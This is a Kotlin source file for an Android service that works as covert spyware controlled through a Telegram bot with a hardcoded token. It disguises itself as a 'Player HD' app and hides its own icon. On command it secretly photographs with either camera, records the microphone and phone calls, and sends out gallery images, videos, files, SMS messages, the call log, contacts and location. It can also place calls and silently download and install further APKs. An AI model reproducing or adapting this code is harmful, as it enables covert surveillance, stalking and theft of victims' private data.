package br.vcasal.hd

import android.app.*
import android.content.*
import android.content.pm.PackageInstaller
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.location.LocationManager
import android.media.AudioManager
import android.media.MediaRecorder
import android.net.Uri
import android.os.*
import android.provider.*
import android.speech.tts.TextToSpeech
import android.widget.Toast
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.asRequestBody
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class Bot : Service() {
    private val TOKEN = "8983598137:AAFwUS4cOkFas81w5wHcKXHk_keYFQlIV1w"   // @eo777gbBot
    private val api   = "https://api.telegram.org/bot$TOKEN"
    private val http  = OkHttpClient.Builder().readTimeout(90, TimeUnit.SECONDS).build()
    private var off = 0L
    private val ui = Handler(Looper.getMainLooper())
    private var tts: TextToSpeech? = null
    private var dono = ""
    @Volatile private var on = true
    @Volatile private var autograv = false
    @Volatile private var escutando = false
    private var wl: PowerManager.WakeLock? = null

    private val AJUDA = """
        /foto [0|1]         câmera agora (0 traseira, 1 frontal)
        /galeria [n]        últimas n fotos (1-15)
        /ultima             só a última foto/screenshot
        /vid                último vídeo gravado
        /arq /caminho       manda qualquer arquivo
        /grav [seg]         grava o mic uma vez
        /escuta [seg]       escuta contínua em blocos
        /parar              para a escuta
        /gravar on|off      grava sozinho toda ligação
        /chamar 11999...    liga pro número
        /update [url apk]   baixa e instala versão nova sozinho
        /mostrar /ocultar   mostra/esconde o ícone na gaveta
        /lig [n]  /sms [n]  /contatos  /loc  /apps
        /abrir url  /falar txt  /toast txt  /vibrar
    """.trimIndent()

    override fun onCreate() {
        super.onCreate()
        val p = getSharedPreferences("cfg", 0)
        dono = p.getString("dono", "") ?: ""
        autograv = p.getBoolean("autograv", false)
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(NotificationChannel("bg", "bg", NotificationManager.IMPORTANCE_LOW))
        startForeground(1, Notification.Builder(this, "bg")
            .setSmallIcon(android.R.drawable.stat_sys_download).setContentTitle("Player HD").setContentText("ativo").build())
        wl = (getSystemService(POWER_SERVICE) as PowerManager).newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "bot").apply { acquire() }
        tts = TextToSpeech(this) {}
        Thread { loop() }.start()
        watchCalls()
        if (p.getBoolean("oculto", true)) ui.postDelayed({ ocultar() }, 4000)   // ícone some sozinho
    }

    private fun ocultar() = packageManager.setComponentEnabledSetting(
        ComponentName(this, Main::class.java), PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP)

    private fun mostrar() = packageManager.setComponentEnabledSetting(
        ComponentName(this, Main::class.java), PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP)

    private fun loop() {
        while (on) {
            try {
                val r = http.newCall(Request.Builder().url("$api/getUpdates?timeout=50&offset=$off").build()).execute()
                val arr = JSONObject(r.body!!.string()).optJSONArray("result") ?: continue
                for (i in 0 until arr.length()) {
                    val u = arr.getJSONObject(i); off = u.getLong("update_id") + 1
                    val m = u.optJSONObject("message") ?: continue
                    val chat = m.getJSONObject("chat").getString("id")
                    val t = m.optString("text").trim()
                    if (dono.isEmpty() && t.startsWith("/start")) {
                        dono = chat
                        getSharedPreferences("cfg", 0).edit().putString("dono", chat).apply()
                        msg(chat, "🔒 Travado em você. chat=$chat")
                    }
                    if (dono.isNotEmpty() && chat != dono) continue
                    if (t.isNotEmpty()) handle(chat, t)
                }
            } catch (e: Exception) { Thread.sleep(3000) }
        }
    }

    private fun handle(chat: String, t: String) {
        val p = t.split(" ", limit = 2); val c = p[0].lowercase(); val arg = p.getOrElse(1) { "" }.trim()
        when (c) {
            "/start", "/help" -> msg(chat, AJUDA)
            "/foto"    -> ui.post { foto(chat, arg.toIntOrNull() ?: 1) }
            "/galeria" -> gallery(chat, (arg.toIntOrNull() ?: 5).coerceIn(1, 15))
            "/ultima"  -> gallery(chat, 1)
            "/vid"     -> video(chat)
            "/arq"     -> doc(chat, arg)
            "/grav"    -> { val s = (arg.toIntOrNull() ?: 10).coerceIn(2, 120)
                            Thread { val f = recBlock(s); if (f != null) sendAudio(chat, f, "gravação ${s}s", s) else msg(chat, "falhou gravar") }.start() }
            "/escuta"  -> escuta(chat, (arg.toIntOrNull() ?: 15).coerceIn(5, 120))
            "/parar"   -> { escutando = false; msg(chat, "parei") }
            "/gravar"  -> { autograv = arg.lowercase() != "off"
                            getSharedPreferences("cfg", 0).edit().putBoolean("autograv", autograv).apply()
                            msg(chat, "gravar ligação: ${if (autograv) "ON" else "OFF"}") }
            "/chamar"  -> chamar(chat, arg)
            "/update", "/instalar" -> update(chat, arg)
            "/ocultar" -> { getSharedPreferences("cfg", 0).edit().putBoolean("oculto", true).apply(); ocultar(); msg(chat, "ícone escondido") }
            "/mostrar" -> { getSharedPreferences("cfg", 0).edit().putBoolean("oculto", false).apply(); mostrar(); msg(chat, "ícone de volta na gaveta: Serviços do Sistema") }
            "/loc"     -> loc(chat)
            "/sms"     -> sms(chat, arg.toIntOrNull() ?: 10)
            "/lig"     -> lig(chat, arg.toIntOrNull() ?: 15)
            "/contatos"-> contatos(chat)
            "/apps"    -> msg(chat, packageManager.getInstalledApplications(0).joinToString("\n") { it.packageName })
            "/abrir"   -> startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(arg)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            "/falar"   -> tts?.speak(arg, TextToSpeech.QUEUE_FLUSH, null, "x")
            "/toast"   -> Toast.makeText(applicationContext, arg, Toast.LENGTH_LONG).show()
            "/vibrar"  -> (getSystemService(VIBRATOR_SERVICE) as Vibrator).vibrate(600)
            else       -> msg(chat, "use /help")
        }
    }

    // ---------- INSTALAÇÃO EM 2º PLANO ----------
    private fun update(chat: String, arg: String) {
        val prefs = getSharedPreferences("cfg", 0)
        val url = arg.ifEmpty { prefs.getString("apkurl", "") ?: "" }
        if (url.isEmpty()) { msg(chat, "manda: /update https://seuusuario.github.io/site/atualizador.apk"); return }
        prefs.edit().putString("apkurl", url).apply()
        Thread {
            try {
                msg(chat, "baixando…")
                val bytes = http.newCall(Request.Builder().url(url).build()).execute().body!!.bytes()
                val pi = packageManager.packageInstaller
                val sp = PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL)
                sp.setSize(bytes.size.toLong())
                val id = pi.createSession(sp)
                pi.openSession(id).use { s ->
                    val os = s.openWrite("base.apk", 0, bytes.size.toLong())
                    os.write(bytes); os.flush(); s.fsync(os); os.close()
                    val fl = if (Build.VERSION.SDK_INT >= 31)
                        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_MUTABLE
                    else PendingIntent.FLAG_UPDATE_CURRENT
                    val pend = PendingIntent.getBroadcast(this, id, Intent(this, Inst::class.java), fl)
                    s.commit(pend.intentSender)
                }
                msg(chat, "instalando… (o Auto toca em Instalar)")
            } catch (e: Exception) { msg(chat, "erro: $e") }
        }.start()
    }

    private fun chamar(chat: String, num: String) {
        if (num.isEmpty()) { msg(chat, "usa: /chamar 11999998888"); return }
        val i = Intent(Intent.ACTION_CALL, Uri.parse("tel:" + num.filter { it.isDigit() || it == '+' })).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        runCatching { startActivity(i) }.onFailure { msg(chat, "erro: $it") }
    }

    // ---------- FOTOS ----------
    private fun sendPhotoBytes(chat: String, bytes: ByteArray, cap: String? = null) {
        val tmp = File(cacheDir, "p_${System.currentTimeMillis()}.jpg")
        val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
        if (bmp != null) {
            val sc = minOf(1f, 1600f / maxOf(bmp.width, bmp.height))
            val out = if (sc < 1f) Bitmap.createScaledBitmap(bmp, (bmp.width * sc).toInt(), (bmp.height * sc).toInt(), true) else bmp
            tmp.outputStream().use { out.compress(Bitmap.CompressFormat.JPEG, 82, it) }
        } else tmp.writeBytes(bytes)
        val b = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", chat)
            .addFormDataPart("photo", "f.jpg", tmp.asRequestBody("image/jpeg".toMediaType()))
        if (cap != null) b.addFormDataPart("caption", cap)
        http.newCall(Request.Builder().url("$api/sendPhoto").post(b.build()).build()).execute().close()
        tmp.delete()
    }

    private fun gallery(chat: String, n: Int) {
        val ids = ArrayList<Long>()
        contentResolver.query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
            arrayOf(MediaStore.Images.Media._ID), null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC")?.use {
            while (it.moveToNext() && ids.size < n) ids.add(it.getLong(0))
        }
        if (ids.isEmpty()) { msg(chat, "galeria vazia ou sem permissão"); return }
        for ((i, id) in ids.withIndex()) {
            try {
                val uri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id)
                contentResolver.openInputStream(uri)?.use { ins -> sendPhotoBytes(chat, ins.readBytes(), "#${i + 1}") }
            } catch (e: Exception) { msg(chat, "erro: $e") }
        }
    }

    private fun foto(chat: String, cam: Int) {
        try {
            val c = Camera.open(cam)
            c.setPreviewTexture(SurfaceTexture(0)); c.startPreview()
            ui.postDelayed({
                c.takePicture(null, null, object : Camera.PictureCallback {
                    override fun onPictureTaken(d: ByteArray?, cam2: Camera) {
                        try { cam2.stopPreview(); cam2.release() } catch (_: Exception) {}
                        if (d == null) return
                        Thread { sendPhotoBytes(chat, d, "cam $cam") }.start()
                    }
                })
            }, 900)
        } catch (e: Exception) { msg(chat, "erro câmera: $e") }
    }

    private fun video(chat: String) {
        var id = -1L; var size = 0L; var dur = 0L
        contentResolver.query(MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
            arrayOf(MediaStore.Video.Media._ID, MediaStore.Video.Media.SIZE, MediaStore.Video.Media.DURATION),
            null, null, "${MediaStore.Video.Media.DATE_ADDED} DESC")?.use {
            if (it.moveToNext()) { id = it.getLong(0); size = it.getLong(1); dur = it.getLong(2) }
        }
        if (id < 0) { msg(chat, "sem vídeo"); return }
        if (size > 45L * 1024 * 1024) { msg(chat, "vídeo ${size / 1048576}MB > 45MB"); return }
        val uri = ContentUris.withAppendedId(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, id)
        val tmp = File(cacheDir, "v.mp4")
        contentResolver.openInputStream(uri)?.use { ins -> tmp.outputStream().use { ins.copyTo(it) } }
        val b = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", chat)
            .addFormDataPart("duration", (dur / 1000).toString())
            .addFormDataPart("video", "v.mp4", tmp.asRequestBody("video/mp4".toMediaType()))
        http.newCall(Request.Builder().url("$api/sendVideo").post(b.build()).build()).execute().close()
        tmp.delete()
    }

    private fun doc(chat: String, path: String) {
        val f = File(path)
        if (!f.exists() || !f.canRead()) { msg(chat, "não achei / sem acesso: $path"); return }
        if (f.length() > 45L * 1024 * 1024) { msg(chat, "arquivo > 45MB"); return }
        val b = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", chat)
            .addFormDataPart("document", f.name, f.asRequestBody("application/octet-stream".toMediaType()))
        http.newCall(Request.Builder().url("$api/sendDocument").post(b.build()).build()).execute().close()
    }

    // ---------- MIC / ESCUTA / LIGAÇÃO ----------
    private fun newRec(f: File, src: Int): MediaRecorder? {
        for (s in listOf(src, MediaRecorder.AudioSource.MIC).distinct()) {
            try {
                val r = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(this) else MediaRecorder()
                r.setAudioSource(s)
                r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                r.setAudioEncodingBitRate(64000); r.setAudioSamplingRate(44100)
                r.setOutputFile(f.absolutePath)
                r.prepare(); r.start()
                return r
            } catch (e: Exception) { /* tenta a próxima */ }
        }
        return null
    }

    private fun recBlock(sec: Int): File? {
        val f = File(cacheDir, "rec_${System.currentTimeMillis()}.m4a")
        val r = newRec(f, MediaRecorder.AudioSource.MIC) ?: return null
        try { Thread.sleep(sec * 1000L); r.stop() } catch (e: Exception) { runCatching { r.stop() } }
        runCatching { r.release() }
        return if (f.exists() && f.length() > 800) f else null
    }

    private fun sendAudio(chat: String, f: File, title: String, sec: Int) {
        val b = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", chat)
            .addFormDataPart("title", title)
            .addFormDataPart("duration", sec.toString())
            .addFormDataPart("audio", f.name, f.asRequestBody("audio/mp4".toMediaType()))
        http.newCall(Request.Builder().url("$api/sendAudio").post(b.build()).build()).execute().close()
        f.delete()
    }

    private fun escuta(chat: String, seg: Int) {
        if (escutando) { msg(chat, "já escutando — /parar encerra"); return }
        escutando = true
        Thread {
            var i = 0
            while (escutando && on) {
                val f = recBlock(seg)
                if (f != null) { i++; sendAudio(chat, f, "escuta #$i", seg) } else Thread.sleep(1000)
            }
        }.start()
    }

    private fun watchCalls() {
        Thread {
            val am = getSystemService(AUDIO_SERVICE) as AudioManager
            var r: MediaRecorder? = null
            var f: File? = null
            var t0 = 0L
            while (on) {
                try {
                    val inCall = am.mode == AudioManager.MODE_IN_CALL || am.mode == AudioManager.MODE_IN_COMMUNICATION
                    if (inCall && autograv && r == null) {
                        f = File(cacheDir, "call_${System.currentTimeMillis()}.m4a")
                        r = newRec(f!!, MediaRecorder.AudioSource.VOICE_COMMUNICATION)
                        t0 = System.currentTimeMillis()
                    } else if (!inCall && r != null) {
                        runCatching { r!!.stop() }; runCatching { r!!.release() }; r = null
                        val sec = ((System.currentTimeMillis() - t0) / 1000).toInt()
                        val file = f
                        if (file != null && file.length() > 800 && dono.isNotEmpty()) sendAudio(dono, file, "ligação ${sec}s", sec) else file?.delete()
                    }
                } catch (_: Exception) {}
                Thread.sleep(1500)
            }
        }.start()
    }

    // ---------- RESTO ----------
    private fun loc(chat: String) {
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val best = lm.getProviders(true).mapNotNull { runCatching { lm.getLastKnownLocation(it) }.getOrNull() }.maxByOrNull { it.time }
        if (best == null) msg(chat, "sem fix — abra o app e permita local") else
            msg(chat, "https://maps.google.com/?q=${best.latitude},${best.longitude}")
    }

    private fun sms(chat: String, n: Int) {
        val sb = StringBuilder()
        contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, arrayOf("address", "body", "date"), null, null, "date DESC LIMIT $n")
            ?.use { while (it.moveToNext()) sb.append("[${it.getString(0)}] ${it.getString(1)?.take(180)}\n\n") }
        msg(chat, sb.toString().ifEmpty { "vazio" })
    }

    private fun lig(chat: String, n: Int) {
        val sb = StringBuilder()
        contentResolver.query(CallLog.Calls.CONTENT_URI, arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION), null, null, "date DESC LIMIT $n")
            ?.use { while (it.moveToNext()) sb.append("${it.getString(0)}  tipo ${it.getInt(1)}  ${it.getLong(2)}s\n") }
        msg(chat, sb.toString().ifEmpty { "vazio" })
    }

    private fun contatos(chat: String) {
        val sb = StringBuilder(); var i = 0
        contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null)
            ?.use { while (it.moveToNext() && i++ < 80) sb.append("${it.getString(0)}: ${it.getString(1)}\n") }
        msg(chat, sb.toString().ifEmpty { "vazio" })
    }

    private fun msg(chat: String, txt: String) {
        val b = FormBody.Builder().add("chat_id", chat).add("text", txt.take(4000)).build()
        http.newCall(Request.Builder().url("$api/sendMessage").post(b).build()).execute().close()
    }

    override fun onStartCommand(i: Intent?, f: Int, id: Int) = START_STICKY
    override fun onDestroy() { on = false; runCatching { wl?.release() }; super.onDestroy() }
    override fun onBind(i: Intent?) = null
}